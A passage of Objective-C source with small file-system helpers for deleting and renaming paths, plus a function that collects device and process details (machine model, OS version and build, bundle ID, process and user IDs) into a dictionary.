    if (S_ISDIR(st.st_mode))
        return rmdir(p) == 0;
    return unlink(p) == 0;
}

BOOL hd_rename(NSString *from, NSString *to) {
    return rename(from.fileSystemRepresentation, to.fileSystemRepresentation) == 0;
}

// MARK: - Identity

NSDictionary *hd_identity(void) {
    struct utsname u;
    uname(&u);
    NSOperatingSystemVersion v = [NSProcessInfo processInfo].operatingSystemVersion;
    NSString *build = @"";
    size_t len = 0;
    if (sysctlbyname("kern.osversion", NULL, &len, NULL, 0) == 0 && len) {
        char *b = malloc(len);
        if (b && sysctlbyname("kern.osversion", b, &len, NULL, 0) == 0) build = @(b);
        free(b);
    }
    return @{ @"machine": @(u.machine),
              @"os": [NSString stringWithFormat:@"%ld.%ld.%ld", (long)v.majorVersion, (long)v.minorVersion, (long)v.patchVersion],
              @"build": build, @"bundleID": [NSBundle mainBundle].bundleIdentifier ?: @"",
              @"pid": @(getpid()), @"uid": @(getuid()) };
}
